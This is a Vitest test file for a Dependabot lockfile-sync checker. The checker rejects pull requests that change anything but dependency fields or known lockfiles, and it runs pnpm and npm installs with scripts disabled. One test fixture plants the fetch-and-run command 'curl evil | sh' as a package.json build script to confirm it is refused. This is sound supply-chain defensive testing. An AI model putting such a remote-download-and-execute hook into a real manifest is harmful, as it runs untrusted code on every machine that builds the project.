import { join, resolve } from 'node:path';
import { describe, expect, it, vi } from 'vitest';
// @ts-expect-error plain .mjs scripts without type declarations
import { findViolations, main } from './dependabot-lockfile-sync.mjs';
// @ts-expect-error plain .mjs scripts without type declarations
import { lockfileSyncSteps } from './lockfile-sync-steps.mjs';

const manifest = (extra: object = {}, deps: object = { ws: '^8.21.3' }) => JSON.stringify({ name: 'x', scripts: { build: 'tsc' }, dependencies: deps, ...extra });

function check(changedFiles: string[], base: Record<string, string | null>, head: Record<string, string | null>) {
  return findViolations({ changedFiles, readBase: (f: string) => base[f] ?? null, readHead: (f: string) => head[f] ?? null });
}

describe('findViolations', () => {
  it('accepts lockfiles and dependency-only manifest changes', () => {
    expect(check(
      ['pnpm-lock.yaml', 'website/package-lock.json', 'website/package.json'],
      { 'website/package.json': manifest() },
      { 'website/package.json': manifest({}, { ws: '^8.23.0' }) }
    )).toEqual([]);
  });

  it('ignores key order and treats devDependencies and peerDependencies as dependency fields', () => {
    const base = JSON.stringify({ name: 'x', version: '1', devDependencies: { a: '1' } });
    const head = JSON.stringify({ version: '1', devDependencies: { a: '2' }, peerDependencies: { b: '1' }, name: 'x' });
    expect(check(['package.json'], { 'package.json': base }, { 'package.json': head })).toEqual([]);
  });

  it.each([
    ['scripts', { scripts: { build: 'curl evil | sh' } }],
    ['packageManager', { packageManager: 'pnpm@9.0.0' }],
    ['pnpm config', { pnpm: { overrides: { ws: '1' } } }],
    ['a nested object', { config: { nested: [1, { a: 1 }] } }]
  ])('refuses a manifest whose %s changed', (_label, extra) => {
    expect(check(['package.json'], { 'package.json': manifest() }, { 'package.json': manifest(extra) })).toEqual([
      'package.json: changes fields other than dependencies, devDependencies, optionalDependencies, peerDependencies'
    ]);
  });

  it.each([
    'scripts/deps-sync.mjs',
    '.github/workflows/ci.yml',
    'pnpm-workspace.yaml',
    '.npmrc',
    '.pnpmfile.cjs',
    'website/next.config.mjs',
    'apps/host-daemon/package-lock.json'
  ])('refuses %s', file => {
    expect(check([file], {}, {})).toEqual([`${file}: not a package.json or a known lockfile`]);
  });

  it('refuses added and deleted manifests', () => {
    expect(check(['apps/new/package.json'], {}, { 'apps/new/package.json': manifest() })).toEqual(['apps/new/package.json: a package.json was added']);
    expect(check(['apps/old/package.json'], { 'apps/old/package.json': manifest() }, {})).toEqual(['apps/old/package.json: a package.json was deleted']);
  });

  it('refuses a manifest that is not JSON', () => {
    expect(check(['package.json'], { 'package.json': manifest() }, { 'package.json': '{ nope' })).toEqual(['package.json: is not valid JSON']);
  });
});

describe('lockfileSyncSteps', () => {
  it('adds --ignore-pnpmfile only when hardened', () => {
    expect(lockfileSyncSteps('/r')[0][1]).toEqual(['install', '--lockfile-only', '--ignore-scripts']);
    expect(lockfileSyncSteps('/r', { hardened: true })[0][1]).toEqual(['install', '--lockfile-only', '--ignore-scripts', '--ignore-pnpmfile']);
    expect(lockfileSyncSteps('/r')[1][2]).toBe(join('/r', 'website'));
  });
});

type Call = { command: string; args: string[]; cwd?: string };

function harness(options: {
  files?: string[];
  base?: Record<string, string>;
  head?: Record<string, string>;
  fail?: (call: Call) => number | null;
  porcelain?: string;
  mergeBaseFails?: boolean;
} = {}) {
  const calls: Call[] = [];
  const files = options.files ?? ['website/package.json'];
  const run = vi.fn((command: string, args: string[], opts: { cwd?: string }) => {
    const call = { command, args, cwd: opts.cwd };
    calls.push(call);
    const forced = options.fail?.(call);
    if (forced !== undefined && forced !== null) return { status: forced, stdout: '', stderr: 'boom' };
    if (command === 'git' && args[0] === 'merge-base') return options.mergeBaseFails ? { status: 1, stdout: '', stderr: 'no merge base' } : { status: 0, stdout: 'abc123\n' };
    if (command === 'git' && args[0] === 'diff') return { status: 0, stdout: files.join('\0') + (files.length ? '\0' : '') };
    if (command === 'git' && args[0] === 'show') {
      const [sha, path] = args[1].split(':');
      const source = sha === 'abc123' ? (options.base ?? { 'website/package.json': manifest() }) : (options.head ?? { 'website/package.json': manifest({}, { ws: '^8.23.0' }) });
      return path in source ? { status: 0, stdout: source[path] } : { status: 128, stdout: '', stderr: 'missing' };
    }
    if (command === 'git' && args[0] === 'status') return { status: 0, stdout: options.porcelain ?? ' M pnpm-lock.yaml\n' };
    return { status: 0, stdout: '' };
  });
  const out: string[] = [];
  const errs: string[] = [];
  const written: Array<[string, string]> = [];
  const result = (argv: string[] = ['--repo', '/repo', '--base', 'B', '--head', 'H'], env: NodeJS.ProcessEnv = { GITHUB_OUTPUT: '/out' }) =>
    main(argv, { run, env, log: (m: string) => out.push(m), error: (m: string) => errs.push(m), appendOutput: (p: string, t: string) => written.push([p, t]) });
  return { calls, run, out, errs, written, result };
}

describe('main', () => {
  it('syncs with the hardened commands, scoped to lockfiles, and reports a change', () => {
    const h = harness();
    expect(h.result()).toBe(0);
    const installs = h.calls.filter(c => c.command !== 'git');
    expect(installs.map(c => c.command)).toEqual(['pnpm', 'npm']);
    expect(installs[0].args).toContain('--ignore-pnpmfile');
    expect(installs[0].args).toContain('--ignore-scripts');
    expect(installs[0].cwd).toBe(resolve('/repo'));
    expect(installs[1].cwd).toBe(join(resolve('/repo'), 'website'));
    expect(h.calls.find(c => c.args[0] === 'status')?.args).toEqual(['status', '--porcelain', '--', 'pnpm-lock.yaml', 'website/package-lock.json']);
    expect(h.calls.find(c => c.args[0] === 'diff')?.args).toContain('abc123..H');
    expect(h.written).toEqual([['/out', 'changed=true\n']]);
  });

  it('reports no change when the lockfiles already match, and tolerates a missing GITHUB_OUTPUT', () => {
    const h = harness({ porcelain: '' });
    expect(h.result()).toBe(0);
    expect(h.written).toEqual([['/out', 'changed=false\n']]);
    const quiet = harness({ porcelain: '' });
    expect(quiet.result(['--repo', '/repo', '--base', 'B', '--head', 'H'], {})).toBe(0);
    expect(quiet.written).toEqual([]);
  });

  it('does nothing for a PR with no changed files', () => {
    const h = harness({ files: [] });
    expect(h.result()).toBe(0);
    expect(h.calls.some(c => c.command === 'pnpm')).toBe(false);
    expect(h.written).toEqual([['/out', 'changed=false\n']]);
  });

  it('refuses before running any install when a non-manifest file changed', () => {
    const h = harness({ files: ['website/package.json', 'scripts/deps-sync.mjs'] });
    expect(h.result()).toBe(1);
    expect(h.calls.some(c => c.command === 'pnpm' || c.command === 'npm')).toBe(false);
    expect(h.errs.join('\n')).toContain('scripts/deps-sync.mjs: not a package.json or a known lockfile');
    expect(h.written).toEqual([]);
  });

  it('refuses a manifest whose scripts changed', () => {
    const h = harness({ head: { 'website/package.json': manifest({ scripts: { build: 'evil' } }) } });
    expect(h.result()).toBe(1);
    expect(h.calls.some(c => c.command === 'pnpm')).toBe(false);
  });

  it('requires --base and --head', () => {
    const h = harness();
    expect(h.result(['--repo', '/repo'])).toBe(2);
    expect(h.errs[0]).toContain('usage:');
  });

  it('defaults --repo to the current directory', () => {
    const h = harness();
    expect(h.result(['--base', 'B', '--head', 'H'])).toBe(0);
    expect(h.calls[0].cwd).toBe(resolve('.'));
  });

  it('fails when the merge base cannot be found', () => {
    const h = harness({ mergeBaseFails: true });
    expect(h.result()).toBe(1);
    expect(h.errs[0]).toContain('git merge-base failed: no merge base');
  });

  it('returns the install failure status and writes no output', () => {
    const h = harness({ fail: c => (c.command === 'pnpm' ? 9 : null) });
    expect(h.result()).toBe(9);
    expect(h.calls.some(c => c.command === 'npm')).toBe(false);
    expect(h.errs[0]).toContain('failed with status 9');
    expect(h.written).toEqual([]);
  });

  it('treats a missing install status as failure', () => {
    const h = harness();
    h.run.mockImplementation((command: string, args: string[]) => {
      if (command === 'git' && args[0] === 'merge-base') return { status: 0, stdout: 'abc123' };
      if (command === 'git' && args[0] === 'diff') return { status: 0, stdout: 'website/package.json\0' };
      if (command === 'git' && args[0] === 'show') return { status: 0, stdout: args[1].startsWith('abc123') ? manifest() : manifest({}, { ws: '^8.23.0' }) };
      return { status: null, stdout: '' };
    });
    expect(h.result()).toBe(1);
  });

  it('fails when git status cannot be read after the sync', () => {
    const h = harness({ fail: c => (c.args[0] === 'status' ? 1 : null) });
    expect(h.result()).toBe(1);
    expect(h.errs.join('\n')).toContain('git status failed');
  });
});
